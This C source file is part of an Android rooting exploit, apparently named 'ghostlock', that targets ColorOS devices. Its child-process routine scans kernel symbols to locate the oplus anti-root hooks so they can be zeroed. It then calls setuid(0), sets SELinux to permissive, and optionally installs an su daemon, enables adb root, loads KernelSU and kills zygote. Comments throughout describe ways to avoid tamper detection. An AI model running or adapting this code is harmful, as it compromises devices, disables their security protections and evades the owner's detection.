#include "common.h"

int root_child_done;
int root_magica_done;
/* Set by install_child_root when the UMH path succeeds: the kernel spawned
 * the root sh asynchronously, so root_child_done/root_uid_after (cred-patch
 * child only) stay 0 — the final verdict must consult this flag instead. */
int umh_root_done;
/* round 30 (2026-12-27) verification protocol (see common.h):
 *   umh_root_verified   set only by install_umh_root() (umh_root.c) after the
 *                       script's "script RESULT" was seen and its enforce=
 *                       matches the pre-drop SELinux value;
 *   root_su_verified    set by the cred-patch fallback below only when the
 *                       child proved a usable su (report.su_verified). */
int umh_root_verified;
int root_su_verified;
uint8_t selinux_before = 0xff;
uint8_t selinux_after = 0xff;
uint32_t root_uid_before = 0xffffffff;
uint32_t root_uid_after = 0xffffffff;
uint64_t capable_head_before;
uint64_t capable_head_after;
uint64_t init_tasks_prev;
int setgid_ret = -1;
int setuid_ret = -1;
int setenforce_ret = -1;
int setenforce_errno;
uint64_t current_task_addr;
uint64_t current_cred_addr;
uint64_t current_real_cred_addr;
uint64_t current_cred_security_addr;
uint64_t current_real_cred_security_addr;
uint32_t cred_sid_before = 0xffffffff;
uint32_t cred_sid_after = 0xffffffff;
uint32_t real_cred_sid_before = 0xffffffff;
uint32_t real_cred_sid_after = 0xffffffff;
uint32_t target_cred_osid = SELINUX_KERNEL_SID;
uint32_t target_cred_sid = SELINUX_KERNEL_SID;
uint32_t selinux_cred_blob_off = SELINUX_CRED_BLOB_OFF;
int task_walk_iters;
uint64_t task_walk_last_entry;
uint32_t task_walk_last_pid;
uint32_t task_walk_last_tgid;
uint32_t found_task_pid;
uint32_t found_task_tgid;
char found_task_comm[TASK_COMM_LEN + 1];
pid_t root_child_pid = -1;
int root_ready_pipe[2] = {-1, -1};
struct root_shared *root_shared;

/* Defined below; used by the magica_done decision above it. */
static int ksu_module_present(void);

/*
 * AUDIT H-0d (round 2, 2026-12-05): SIG_IGN cannot interrupt a blocked read(),
 * so the kallsyms "20 s guard" never fired and the child could wedge in D
 * state. A real handler (no SA_RESTART) makes the read return EINTR; the
 * timeout is recorded so the caller can refuse to proceed instead of running
 * setuid(0) with live anti-root hooks.
 */
/* AUDIT R42: root_shared is defined in common.h (frozen), so allocate a dedicated
 * MAP_SHARED page for kallsyms_timed_out. A plain static int is COW-private after
 * fork() and the parent's read of it never sees the child's alarm. */
static volatile sig_atomic_t *g_kallsyms_timed_out_shm = NULL;

static void kallsyms_alarm_handler(int sig) {
  (void)sig;
  if (g_kallsyms_timed_out_shm) {
    *g_kallsyms_timed_out_shm = 1;
  }
}

/* AUDIT R42: bounded WNOHANG reap helpers — never block forever on a D-state task. */
static void root_wait_reap_bounded(pid_t pid, int timeout_ms) {
  if (pid <= 0) {
    return;
  }
  int waited_ms = 0;
  for (;;) {
    int st = 0;
    pid_t wp = waitpid(pid, &st, WNOHANG);
    if (wp == pid || (wp < 0 && errno != EINTR)) {
      return;
    }
    if (waited_ms >= timeout_ms) {
      return;
    }
    usleep(100000);
    waited_ms += 100;
  }
}

static void root_kill_and_reap_bounded(pid_t pid, int timeout_ms) {
  if (pid <= 0) {
    return;
  }
  if (kill(pid, SIGKILL) != 0 && errno != ESRCH) {
    pr_warning("root child: kill(%d, SIGKILL) failed errno=%d\n", (int)pid,
               errno);
  }
  root_wait_reap_bounded(pid, timeout_ms);
}

/*
 * round 30 (M-2, 2026-12-27): "usable su" probe for the cred-patch fallback.
 *
 * The fallback used to count `setenforce_ret == 0` (SELinux dropped to
 * permissive) as ROOT success even when no root channel survived the child's
 * exit. A permissive SELinux is NOT root access.
 *
 * A su is considered available only when /system/bin/su — the KSU-created su
 * (preinstalled / re-created per boot by KSU userspace) — is executable for
 * this uid. The embedded su
 * lives at /apex/com.android.virt/bin/su plus a /data/local/tmp/su copy; its
 * files can exist even when its daemon failed, so it is NOT probed by access
 * here — it counts only via install_embedded_su() returning 1 (binary
 * written, daemon forked, its socket observed within the 5 s poll budget),
 * see report.su_install_ret in the report block below.
 *
 * LIMITATIONS: access(X_OK) proves an executable exists, NOT that `su -c id`
 * actually returns uid 0 (a policy-denied su is still X_OK), and the embedded
 * daemon check proves the socket appeared, not that a client exec through it
 * succeeded. This is a real root-channel signal and strictly stronger than
 * "SELinux is permissive", but callers must still confirm `su -c id` before
 * trusting the run end-to-end.
 */
static int su_executable_available(void) {
  return access("/system/bin/su", X_OK) == 0;
}

int spawn_root_child(void) {
  int prot = PROT_READ | PROT_WRITE;
  int flags = MAP_SHARED | MAP_ANONYMOUS;
  /*
   * AUDIT P-4 (round 4, 2026-12-12): these four SYSCHK()s each expand to
   * printf + exit(-1). spawn_root_child() runs ONLY from
   * install_android_root(), which only runs on the UMH-failure fallback — i.e.
   * with *ashmem_misc.fops still the fake table (try_cfi_stage() restores it
   * only after install_android_root returns). Exiting here therefore leaves a
   * dangling file_operations table -> PANIC_ON_OOPS, which is strictly worse
   * than a failed fallback.
   *
   * Round 3 fixed exactly this reasoning for root.c:1248 (the SELinux restore)
   * and missed these four. They now report failure the normal way; the caller
   * already does `if (!spawn_root_child()) return 0;`.
   */
  if (g_kallsyms_timed_out_shm) {
    munmap((void *)g_kallsyms_timed_out_shm, 4096);
    g_kallsyms_timed_out_shm = NULL;
  }
  void *shm = mmap(NULL, sizeof(*root_shared), prot, flags, -1, 0);
  if (shm == MAP_FAILED) {
    pr_warning("root child: mmap(root_shared) failed errno=%d — cannot spawn\n",
               errno);
    fsync(STDERR_FILENO);
    return 0;
  }
  root_shared = shm;
  memset(root_shared, 0, sizeof(*root_shared));
  /* AUDIT R42: shared kallsyms timeout flag page visible to both parent and child. */
  g_kallsyms_timed_out_shm = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                  MAP_SHARED | MAP_ANONYMOUS, -1, 0);
  if (g_kallsyms_timed_out_shm == MAP_FAILED) {
    pr_warning("root child: mmap(timeout flag) failed errno=%d — cannot spawn\n",
               errno);
    fsync(STDERR_FILENO);
    g_kallsyms_timed_out_shm = NULL;
    munmap(root_shared, sizeof(*root_shared));
    root_shared = NULL;
    return 0;
  }
  *g_kallsyms_timed_out_shm = 0;
  root_ready_pipe[0] = root_ready_pipe[1] = -1;
  /* AUDIT R42: pipe2(O_CLOEXEC). */
  if (pipe2(root_ready_pipe, O_CLOEXEC) != 0) {
    pr_warning("root child: pipe2(root_ready_pipe) failed errno=%d\n", errno);
    fsync(STDERR_FILENO);
    munmap((void *)g_kallsyms_timed_out_shm, 4096);
    g_kallsyms_timed_out_shm = NULL;
    munmap(root_shared, sizeof(*root_shared));
    root_shared = NULL;
    return 0;
  }

  root_child_pid = fork();
  if (root_child_pid < 0) {
    pr_warning("root child: fork() failed errno=%d — cannot spawn\n", errno);
    fsync(STDERR_FILENO);
    close(root_ready_pipe[0]);
    close(root_ready_pipe[1]);
    root_ready_pipe[0] = root_ready_pipe[1] = -1;
    root_child_pid = -1;
    /* AUDIT R42: also unmap root_shared and timeout page on fork failure. */
    munmap((void *)g_kallsyms_timed_out_shm, 4096);
    g_kallsyms_timed_out_shm = NULL;
    munmap(root_shared, sizeof(*root_shared));
    root_shared = NULL;
    return 0;
  }
  if (root_child_pid == 0) {
    close(root_ready_pipe[0]);
    root_ready_pipe[0] = -1;

    prctl(PR_SET_NAME, "ll_root_child");
    char ready = 1;
    /*
     * CHILD. A write failure here means the parent will never see "ready" and
     * will fail the spawn by itself; the child must simply die quietly with
     * _exit (never pr_error's exit(), which would run the parent's atexit
     * handlers in a forked child).
     */
    if (write(root_ready_pipe[1], &ready, sizeof(ready)) !=
        (ssize_t)sizeof(ready)) {
      close(root_ready_pipe[1]);
      root_ready_pipe[1] = -1;
      _exit(3);
    }
    /* AUDIT R42: close ready pipe write end right after writing ready. */
    close(root_ready_pipe[1]);
    root_ready_pipe[1] = -1;

    // AUDIT R42: child waits up to 90s for parent's go signal.
    for (int i = 0; i < 90000; i++) {
      if (atomic_load(&root_shared->go)) {
        break;
      }
      usleep(1000);
    }
    if (!atomic_load(&root_shared->go)) {
      _exit(2);
    }

    /* oplus anti-root neutralization (oppo-unhook parity): the child's
     * cred is ALREADY patched to uid 0 by the parent, so kallsyms shows
     * real addresses. Scan for the ColorOS security hook arrays BEFORE
     * setuid(0) — that syscall is what oplus_root_check detects. The
     * parent zeroes the arrays, then we proceed undetected.
     * AUDIT (run148): no oplus symbols in the first 2MB — also dump the
     * FULL kallsyms to /data/local/tmp/ksyms.txt for offline analysis,
     * restore kptr_restrict after the scan, and guard the read with
     * SIGALRM (kallsyms seq_file reads can hang forever).
     * round 30 (L-2): the dump path is unlinked immediately after creation
     * (see below) and is never left behind; it exists only as our private
     * fd for this child and disappears before we start the scan. */
    {
      uint64_t pre = 0, post = 0;
      int kf = open("/proc/sys/kernel/kptr_restrict", O_WRONLY | O_CLOEXEC);
      int saved_kptr = 2;
      {
        int kr = open("/proc/sys/kernel/kptr_restrict", O_RDONLY | O_CLOEXEC);
        if (kr >= 0) {
          char kb[16] = {0};
          ssize_t n = read(kr, kb, sizeof(kb) - 1);
          close(kr);
          if (n > 0) {
            saved_kptr = atoi(kb);
          }
        }
      }
      if (kf >= 0) {
        (void)write(kf, "0\n", 2);
        close(kf);
      }
      /*
       * AUDIT H-0d (round 2, 2026-12-05): a SIG_IGN'd SIGALRM does NOT
       * interrupt a blocked read(), so the old "guard" could never fire and a
       * wedged kallsyms seq_file would park this child in D state forever.
       * Install a real handler (no SA_RESTART) so the read returns EINTR.
       */
      struct sigaction sa_old, sa_new;
      memset(&sa_new, 0, sizeof(sa_new));
      sa_new.sa_handler = kallsyms_alarm_handler;
      sigemptyset(&sa_new.sa_mask);
      sa_new.sa_flags = 0; /* no SA_RESTART: we want EINTR */
      sigaction(SIGALRM, &sa_new, &sa_old);
      // AUDIT R42: kallsyms timeout is 12s and shared via MAP_SHARED page.
      if (g_kallsyms_timed_out_shm) {
        *g_kallsyms_timed_out_shm = 0;
      }
      alarm(12);
      int scan_failed = 0;
      int ksfd = open("/proc/kallsyms", O_RDONLY | O_CLOEXEC);
      /*
       * AUDIT A-11 (round 25, 2026-12-12): this open used to be
       * O_WRONLY|O_CREAT|O_TRUNC with no O_NOFOLLOW, and the writer is this
       * child AFTER its cred has been patched to uid 0 with full caps and
       * after SELinux has been set permissive. /data/local/tmp is a
       * shell:shell 0771 shell_data_file directory, so any shell-uid process
       * could pre-plant /data/local/tmp/ksyms.txt as a symlink and have this
       * root-credentialled write follow it — an arbitrary-file overwrite of up
       * to 8 MB of kallsyms text with SELinux off.
       *
       * umh_root.c's create_script_exclusive() already uses O_EXCL|O_NOFOLLOW
       * for exactly this reason; the kallsyms dump was the one path that did
       * not. Unlink-then-O_EXCL|O_NOFOLLOW closes the symlink vector (a
       * hostile file at the path makes the create fail, after which we simply
       * skip the dump instead of writing into it), and 0600 keeps the
       * kernel-address content out of other processes' reach while it exists.
       * round 30 (L-2): the old claim "the launcher removes the file" was
       * FALSE (start.sh has no such rm; a 0600 root-owned ksyms.txt with
       * kernel addresses stayed behind). We now unlink the path immediately
       * after the exclusive open succeeds: the unlinked inode remains
       * reachable only through our fd (we still write the full dump to it
       * for offline analysis), and no path entry exists during or after the
       * scan — even on timeout, signal or crash. On a hostile pre-planted
       * file the O_EXCL open fails, we do NOT touch that file, and the dump
       * is skipped.
       */
      unlink("/data/local/tmp/ksyms.txt");
      int dumpfd = open("/data/local/tmp/ksyms.txt",
                        O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC,
                        0600);
      if (dumpfd >= 0) {
        /* round 30 (L-2): we created it (O_EXCL|O_NOFOLLOW); drop the name
         * now. All later writes go through the fd; "cleanup" is immediate
         * and cannot be skipped by any error path below. */
        unlink("/data/local/tmp/ksyms.txt");
        /* O_EXCL|O_NOFOLLOW guarantee we created it, but verify anyway: we
         * hold the fd (not the path), so fstat cannot be raced. The child's
         * cred has already been patched (uid==0 and fsuid==0 — see
         * patch_cred_identity's 32-byte write at CRED_UID_OFF), so the file we
         * created must be root-owned. */
        struct stat dst;
        memset(&dst, 0, sizeof(dst));
        if (fstat(dumpfd, &dst) != 0) {
          pr_warning("root child: kallsyms dump fstat failed errno=%d — "
                     "skipping dump\n", errno);
          close(dumpfd);
          dumpfd = -1;
        } else if (!S_ISREG(dst.st_mode) || dst.st_uid != 0) {
          pr_warning("root child: refusing kallsyms dump target "
                     "(mode=%06o uid=%u)\n",
                     (unsigned)dst.st_mode, (unsigned)dst.st_uid);
          close(dumpfd);
          dumpfd = -1;
        }
      }
      if (ksfd < 0) {
        scan_failed = 1; // AUDIT R42: cannot scan kallsyms -> report error
      }
      if (ksfd >= 0) {
        /* 8MB cap: oplus hook arrays live in .data (later in the seq_file;
         * 2MB only covers core text — run149 missed them). */
        size_t cap = 8u << 20;
        char *kbuf = malloc(cap);
        if (!kbuf) {
          scan_failed = 1; // AUDIT R42
        }
        if (kbuf) {
          size_t klen = 0;
          while (klen < cap) {
            ssize_t n = read(ksfd, kbuf + klen, cap - klen);
            if (n <= 0) {
              break;
            }
            klen += (size_t)n;
          }
          if (dumpfd >= 0) {
            (void)write(dumpfd, kbuf, klen);
          }
          char *p = kbuf;
          char *end = kbuf + klen;
          while (p < end) {
            char *nl = memchr(p, '\n', (size_t)(end - p));
            if (!nl) {
              break;
            }
            *nl = '\0';
            if (strstr(p, "oplus_pre_hook_array")) {
              pre = strtoull(p, NULL, 16);
            } else if (strstr(p, "oplus_post_hook_array")) {
              post = strtoull(p, NULL, 16);
            } else if (strstr(p, "oplus_") || strstr(p, "root_check") ||
                       strstr(p, "security_guard") || strstr(p, " anti")) {
              pr_info("child oplus sym: %s\n", p);
              fsync(STDERR_FILENO);
            }
            p = nl + 1;
          }
          free(kbuf);
        }
        close(ksfd);
      }
      if (dumpfd >= 0) {
        close(dumpfd);
      }
      alarm(0);
      sigaction(SIGALRM, &sa_old, NULL);
      /* restore kptr_restrict (tamper surface otherwise) */
      {
        char kb[8];
        int len = snprintf(kb, sizeof(kb), "%d\n", saved_kptr);
        int kw = open("/proc/sys/kernel/kptr_restrict", O_WRONLY | O_CLOEXEC);
        if (kw >= 0) {
          (void)write(kw, kb, (size_t)len);
          close(kw);
        }
      }
      pr_info("child oplus hooks pre=%016llx post=%016llx\n",
              (unsigned long long)pre, (unsigned long long)post);
      fsync(STDERR_FILENO);
      root_shared->hooks_pre_addr = pre;
      root_shared->hooks_post_addr = post;
      /* AUDIT R42: never publish a normal hooks_ready=1 on scan timeout, ksfd<0
       * or missing key symbols — publish error code -1 so parent refuses. */
      int kallsyms_timed_out =
          (g_kallsyms_timed_out_shm && *g_kallsyms_timed_out_shm) ? 1 : 0;
      if (!scan_failed && !kallsyms_timed_out && pre != 0 && post != 0) {
        atomic_store(&root_shared->hooks_ready, 1);
      } else {
        pr_warning("root child: kallsyms hook scan invalid (scan_failed=%d "
                   "timed_out=%d pre=%016llx post=%016llx) — reporting "
                   "hooks_ready=-1\n",
                   scan_failed, kallsyms_timed_out, (unsigned long long)pre,
                   (unsigned long long)post);
        fsync(STDERR_FILENO);
        atomic_store(&root_shared->hooks_ready, -1);
      }
      // AUDIT R42: child waits max 20s for parent's hooks_zeroed decision.
      for (int i = 0; i < 20000; i++) {
        if (atomic_load(&root_shared->hooks_zeroed)) {
          break;
        }
        usleep(1000);
      }
      char *skip_hook_env = getenv("GHOSTLOCK_SKIP_OPLUS_HOOK_CHECK");
      int skip_hook_check = skip_hook_env && strcmp(skip_hook_env, "1") == 0;
      if (atomic_load(&root_shared->hooks_zeroed) != 1) {
        if (skip_hook_check) {
          pr_warning("root child: GHOSTLOCK_SKIP_OPLUS_HOOK_CHECK=1 — "
                     "proceeding despite hooks_zeroed=%d\n",
                     atomic_load(&root_shared->hooks_zeroed));
          fsync(STDERR_FILENO);
        } else {
          // AUDIT R42: NEVER run setgid(0)/setuid(0) with live anti-root hooks.
          pr_warning("root child: oplus hooks NOT zeroed (hooks_ready=%d "
                     "hooks_zeroed=%d) — refusing setgid/setuid, aborting\n",
                     atomic_load(&root_shared->hooks_ready),
                     atomic_load(&root_shared->hooks_zeroed));
          fsync(STDERR_FILENO);
          struct root_report fail_report;
          memset(&fail_report, 0, sizeof(fail_report));
          fail_report.uid_before = getuid();
          fail_report.uid_after = getuid();
          fail_report.su_verified = 0;
          fail_report.magica_done = 0;
          fail_report.setgid_ret = -1;
          fail_report.setuid_ret = -1;
          root_shared->report = fail_report;
          atomic_store(&root_shared->done, 1);
          _exit(4);
        }
      }
      pr_info("child hooks zeroed=%d (proceeding to setuid)\n",
              atomic_load(&root_shared->hooks_zeroed));
      fsync(STDERR_FILENO);
    }

    struct root_report report;
    memset(&report, 0, sizeof(report));
    report.uid_before = getuid();
    errno = 0;
    report.setgid_ret = setgid(0);
    report.setgid_errno = errno;
    errno = 0;
    report.setuid_ret = setuid(0);
    report.setuid_errno = errno;
    report.uid_after = getuid();
    report.gid_after = getgid();
    report.euid_after = geteuid();
    report.egid_after = getegid();
    int enforce_fd = -1;
    char *keep_enf = getenv("GHOSTLOCK_KEEP_ENFORCING");
    if (!keep_enf || keep_enf[0] != '1') {
      /* default: drop to permissive while the child works (init sid may
       * not cover every op). GHOSTLOCK_KEEP_ENFORCING=1 experiments with
       * staying enforcing — the least-detectable mode if the chain holds. */
      enforce_fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
    }
    if (keep_enf && keep_enf[0] == '1') {
      report.setenforce_ret = 0; /* skipped by request */
      report.setenforce_errno = 0;
    }
    if (enforce_fd >= 0) {
      ssize_t wrote = write(enforce_fd, "0", 1);
      report.setenforce_ret = wrote == 1 ? 0 : -1;
      report.setenforce_errno = wrote == 1 ? 0 : errno;
      close(enforce_fd);
    } else if (!keep_enf || keep_enf[0] != '1') {
      report.setenforce_ret = -1;
      report.setenforce_errno = errno;
    }
    report.su_daemon_pid = -1;
    /* Stealth defaults (run114 aftermath): every filesystem/property
     * artifact we leave behind is a ColorOS tamper-detection signal
     * (ro.debuggable=1 -> security reboot ~20min later; apex su write;
     * wallpaper overwrite). Root access comes from the KSU kernel module
     * + the preinstalled /system/bin/su — the embedded copies are pure
     * detection surface. Opt in per feature:
     *   GHOSTLOCK_EMBED_SU=1   embedded su binary + daemon
     *   GHOSTLOCK_WALLPAPER=1  wallpaper overwrite */
    char *want_su = getenv("GHOSTLOCK_EMBED_SU");
    char *want_wp = getenv("GHOSTLOCK_WALLPAPER");
    if (report.setgid_ret == 0 && report.setuid_ret == 0) {
      if (want_su && want_su[0] == '1') {
        errno = 0;
        report.su_install_ret = install_embedded_su(&report.su_daemon_pid);
        report.su_install_errno = errno;
      } else {
        report.su_install_ret = 0;
        report.su_install_errno = 0;
      }
      if (want_wp && want_wp[0] == '1') {
        errno = 0;
        report.wallpaper_ret = install_embedded_wallpaper();
        report.wallpaper_errno = errno;
      } else {
        report.wallpaper_ret = 0;
        report.wallpaper_errno = 0;
      }
    } else {
      report.su_install_ret = 0;
      report.su_install_errno = EPERM;
      report.wallpaper_ret = 0;
      report.wallpaper_errno = EPERM;
    }
    /* round 30 (M-2): the embedded su path (install_embedded_su() == 1) means
     * the su blob was written, its daemon forked and its socket observed
     * within the 5 s poll budget (see preload.c:301-328). That is the only
     * su proof available at this point; the magica paths below additionally
     * probe /system/bin/su after KSU late-load, and the final publication
     * does the same for the no-magica path. NOTE: this proves a usable su
     * channel exists, not that `su -c id` returned 0 (see
     * su_executable_available()'s limitation note). */
    if (report.su_install_ret == 1) {
      report.su_verified = 1;
    }
    /*
     * Magica jailbreak stages run HERE, in the full-root child (this is
     * the upstream architecture: a root process does the late-load
     * bootstrap). setuid(0) succeeded → this process is real root with
     * kernel-sid cred, and by the time the go-signal is given the parent
     * has already written selinux_state.enforcing=0. Stages:
     *   enable_adb_root  → ro.debuggable=1 / ro.adb.secure=0 + adbd root
     *   try_load         → kernelsu.ko (if present)
     *   soft_reboot      → kill zygote/system_server (ColorOS watchdog)
     * The soft reboot is opt-in: it is skipped unless
     * GHOSTLOCK_MAGICA_SOFT_REBOOT=1 is set (default off).
     */
    {
      char *magica = getenv("GHOSTLOCK_MAGICA");
      /* round 30 (M-6): ONE rule project-wide (umh_root.c umh_env_on(),
       * tools/start.sh): GHOSTLOCK_MAGICA is ON when it starts with '1'
       * (values such as "10" mean ON). The old mismatch was umh_root.c's
       * script using strcmp == "1" while this test used prefix '1'; the
       * script side was fixed to the prefix rule, not this side. */
      if (magica && magica[0] == '1') {
        pr_info("root child: Magica jailbreak mode (running as uid=%d)\n",
                getuid());
        fsync(STDERR_FILENO);
        /* adb-root bootstrap (ro.debuggable etc.) is OFF by default now:
         * it was the loudest ColorOS tamper signal in the run114 window
         * (direct property-area write, readable by any daemon until the
         * next boot). KSU + /system/bin/su already provide root shells.
         * Opt back in with GHOSTLOCK_MAGICA_ADB=1. */
        char *want_adb = getenv("GHOSTLOCK_MAGICA_ADB");
        if (want_adb && want_adb[0] == '1') {
          uint16_t port = 5555;
          char *port_str = getenv("GHOSTLOCK_MAGICA_PORT");
          if (port_str && port_str[0]) {
            int p = atoi(port_str);
            if (p > 0 && p <= 65535) {
              port = (uint16_t)p;
            }
          }
          /*
           * AUDIT H (2026-12-05): adb-root leaves ro.debuggable=1 /
           * ro.adb.secure=0 and a world-readable property area behind, which
           * root.c's own comment calls the loudest ColorOS tamper signal.
           * magica_post_cleanup() existed but was never called — schedule it
           * now (it restores the two props and restarts adbd) unless the
           * operator explicitly wants adb-root to persist.
           */
          int adb_ok = magica_enable_adb_root(port);
          pr_info("root child: adb-root result=%d port=%u\n", adb_ok, port);
          fsync(STDERR_FILENO);
          {
            char *keep = getenv("GHOSTLOCK_KEEP_ADB_ROOT");
            report.adb_root_cleaned = 0;
            if (keep && keep[0] == '1') {
              pr_warning("root child: GHOSTLOCK_KEEP_ADB_ROOT=1 — leaving "
                         "ro.debuggable=1 / ro.adb.secure=0 in place\n");
            } else if (magica_post_cleanup()) {
              report.adb_root_cleaned = 1;
              pr_info("root child: adb-root props restored (post cleanup)\n");
            } else {
              pr_warning("root child: adb-root post cleanup FAILED — "
                         "ro.debuggable may stay 1\n");
            }
            fsync(STDERR_FILENO);
          }
        } else {
          pr_info("root child: adb-root skipped (stealth default; "
                  "GHOSTLOCK_MAGICA_ADB=1 to enable)\n");
          fsync(STDERR_FILENO);
        }
        /* a.so parity: exec libksud.so "late-load" (module load + the
         * persistent ksud daemon that survives the framework restart and
         * is what a.so relies on so the zygote kill does not hard reboot).
         * Requires libksud.so (KSU_LIBKSUD_PATH or a KSU manager app under
         * /data/app). Fall back to direct init_module of a local
         * kernelsu.ko if libksud.so is not present. */
        int ko_result = -1;
        int ko_ok = magica_install_kernelsu_aso(&ko_result);
        if (!ko_ok) {
          pr_info("root child: libksud.so late-load unavailable (result=%d); "
                  "falling back to direct kernelsu.ko init_module\n",
                  ko_result);
          fsync(STDERR_FILENO);
          ko_ok = magica_try_load();
        }
        pr_info("root child: kernelsu load result=%d\n", ko_ok);
        fsync(STDERR_FILENO);
        /* JoinChang ghostlock parity: "su -c load_policy (fix SELinux
         * policycap)". Reload the precompiled sepolicy AFTER KSU
         * late-load so the restarted framework spawns apps against a
         * clean policy (app-crash fix). KSU's LSM hooks survive the
         * reload (kernel hooks, not policy rules). */
        if (ko_ok) {
          int lp_ok = magica_load_policy();
          pr_info("root child: load_policy result=%d\n", lp_ok);
          fsync(STDERR_FILENO);
        }
        /* SOFT REBOOT REORDERED (run114 app-crash fix): the zygote kill
         * used to happen right here while misc.fops was still fake —
         * every app the restarting framework spawned opened ashmem
         * through the hook table and crashed. The child now parks on
         * soft_reboot_go (shared memory) and only kills zygote after
         * the parent restored + verified the real fops in
         * try_cfi_stage. */
        /* SOFT REBOOT NOW OPT-IN ONLY. run116 evidence: killing zygote
         * on this ColorOS build escalates to a FULL kernel reboot within
         * ~45s (uptime reset observed), which unloads the KSU module and
         * defeats the whole point. run115 evidence: with all artifacts
         * cleaned (props untouched, kptr restored, .ko unlinked, adbd
         * alive) the device stays stable 55+ min with KSU loaded and NO
         * zygote kill — the tamper watchdog that rebooted run114 was
         * artifact-driven, not timer-driven. Enable explicitly with
         * GHOSTLOCK_MAGICA_SOFT_REBOOT=1 (parked until fops restore). */
        char *soft_rb = getenv("GHOSTLOCK_MAGICA_SOFT_REBOOT");
        // AUDIT R42: compute magica_done first; park ONLY when soft_rb && magica_done==1.
        {
          int ksu_live = ksu_module_present();
          report.magica_done = (ko_ok && ksu_live) ? 1 : 0;
          pr_info("root child: ksu load result=%d /proc/modules=%d magica_done=%d\n",
                  ko_ok, ksu_live, report.magica_done);
          fsync(STDERR_FILENO);
          if (ko_ok && !ksu_live) {
            pr_warning("root child: init_module reported success but "
                       "/proc/modules has no kernelsu — NOT counting as root\n");
            fsync(STDERR_FILENO);
          }
        }
        if (soft_rb && soft_rb[0] == '1' && report.magica_done == 1) {
          pr_info("root child: parked for soft reboot (fires after fops "
                  "restore)\n");
          fsync(STDERR_FILENO);
          /* round 30 (M-2): parked publication below must already carry the
           * su verdict; /system/bin/su is (re)created by the KSU userspace
           * late-load above, so probe it now, after the load. */
          if (su_executable_available()) {
            report.su_verified = 1;
          }
          root_shared->report = report;
          atomic_store(&root_shared->done, 1);
          for (int i = 0; i < 120000; i++) {
            if (atomic_load(&root_shared->soft_reboot_go)) {
              break;
            }
            usleep(1000);
          }
          if (atomic_load(&root_shared->soft_reboot_go)) {
            pr_info("root child: soft reboot now (fops restored; "
                    "watchdog dodge)\n");
            fsync(STDERR_FILENO);
            /* a.so parity: drop to permissive immediately before the kill
             * so the respawned framework starts clean. ColorOS init
             * restores enforcing after the framework restart. */
            {
              int efd2 = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
              if (efd2 >= 0) {
                (void)write(efd2, "0", 1);
                close(efd2);
              }
            }
            magica_soft_reboot();
            _exit(0);
          }
          pr_warning("root child: soft reboot signal timeout — exiting "
                     "without zygote kill\n");
          fsync(STDERR_FILENO);
          _exit(0);
        }
        pr_info("root child: soft reboot skipped (default off; "
                "GHOSTLOCK_MAGICA_SOFT_REBOOT=1 to enable)\n");
        fsync(STDERR_FILENO);
        /*
         * AUDIT H-7 (2026-12-05): magica_done used to be set unconditionally,
         * so main.c printed "ROOT 成功" even when the KernelSU module never
         * loaded. Bind it to the actual load result AND re-verify from
         * /proc/modules, which is the authoritative signal (the whole point
         * of the 2026-12-05 KSU-load fix in handoff §11.8).
         */
        {
          int ksu_live = ksu_module_present();
          report.magica_done = (ko_ok && ksu_live) ? 1 : 0;
          pr_info("root child: ksu load result=%d /proc/modules=%d "
                  "magica_done=%d\n", ko_ok, ksu_live, report.magica_done);
          fsync(STDERR_FILENO);
          if (ko_ok && !ksu_live) {
            pr_warning("root child: init_module reported success but "
                       "/proc/modules has no kernelsu — NOT counting as root\n");
            fsync(STDERR_FILENO);
          }
        }
        /* round 30 (M-2): probe the KSU-provided /system/bin/su after the
         * module load, before the report is published for the non-parked
         * path. Do not clear an already-proven embedded-su verdict. */
        if (su_executable_available()) {
          report.su_verified = 1;
        }
      }
    }
    /* round 30 (M-2): no-magica path also gets the /system/bin/su probe
     * (preloaded KSU may already provide it) before publishing the report. */
    if (!report.su_verified && su_executable_available()) {
      report.su_verified = 1;
    }
    root_shared->report = report;
    atomic_store(&root_shared->done, 1);
    _exit(report.uid_after == 0 ? 0 : 1);
  }

  close(root_ready_pipe[1]);
  root_ready_pipe[1] = -1;

  /* AUDIT R42: non-blocking ready read with poll + WNOHANG liveness check. */
  int rfl = fcntl(root_ready_pipe[0], F_GETFL);
  if (rfl >= 0) {
    fcntl(root_ready_pipe[0], F_SETFL, rfl | O_NONBLOCK);
  }
  char ready = 0;
  ssize_t got = 0;
  struct timespec ts_s, ts_n;
  clock_gettime(CLOCK_MONOTONIC, &ts_s);
  int64_t deadline_ms =
      (int64_t)ts_s.tv_sec * 1000 + ts_s.tv_nsec / 1000000 + 10000;
  while (got < (ssize_t)sizeof(ready)) {
    clock_gettime(CLOCK_MONOTONIC, &ts_n);
    int64_t now_ms = (int64_t)ts_n.tv_sec * 1000 + ts_n.tv_nsec / 1000000;
    int64_t rem_ms = deadline_ms - now_ms;
    if (rem_ms <= 0) {
      break;
    }
    int st = 0;
    pid_t wp = waitpid(root_child_pid, &st, WNOHANG);
    if (wp == root_child_pid || (wp < 0 && errno != EINTR)) {
      root_child_pid = -1;
      /* Child exited before reporting ready — fail immediately. */
      pr_warning("root child: exited before ready byte (st=0x%x)\n", st);
      break;
    }
    struct pollfd pfd = { .fd = root_ready_pipe[0], .events = POLLIN, .revents = 0 };
    int pt = rem_ms < 200 ? (int)rem_ms : 200;
    int pr = poll(&pfd, 1, pt);
    if (pr < 0) {
      if (errno == EINTR) continue;
      break;
    }
    if (pr > 0 && (pfd.revents & (POLLIN | POLLHUP | POLLERR))) {
      ssize_t n = read(root_ready_pipe[0], &ready, sizeof(ready));
      if (n > 0) {
        got += n;
        break;
      }
      if (n == 0) {
        break;
      }
      if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR) {
        break;
      }
    }
  }
  if (root_ready_pipe[0] >= 0) {
    close(root_ready_pipe[0]); // AUDIT R42: close read end after read attempt
    root_ready_pipe[0] = -1;
  }
  if (got == (ssize_t)sizeof(ready) && ready == 1) {
    return 1;
  }
  /* AUDIT R42: ready read failed/timed out — kill+reap child and clean up all. */
  if (root_child_pid > 0) {
    root_kill_and_reap_bounded(root_child_pid, 5000);
    root_child_pid = -1;
  }
  munmap((void *)g_kallsyms_timed_out_shm, 4096);
  g_kallsyms_timed_out_shm = NULL;
  munmap(root_shared, sizeof(*root_shared));
  root_shared = NULL;
  return 0;
}

/*
 * AUDIT H-7 (2026-12-05): authoritative check that the KernelSU module is
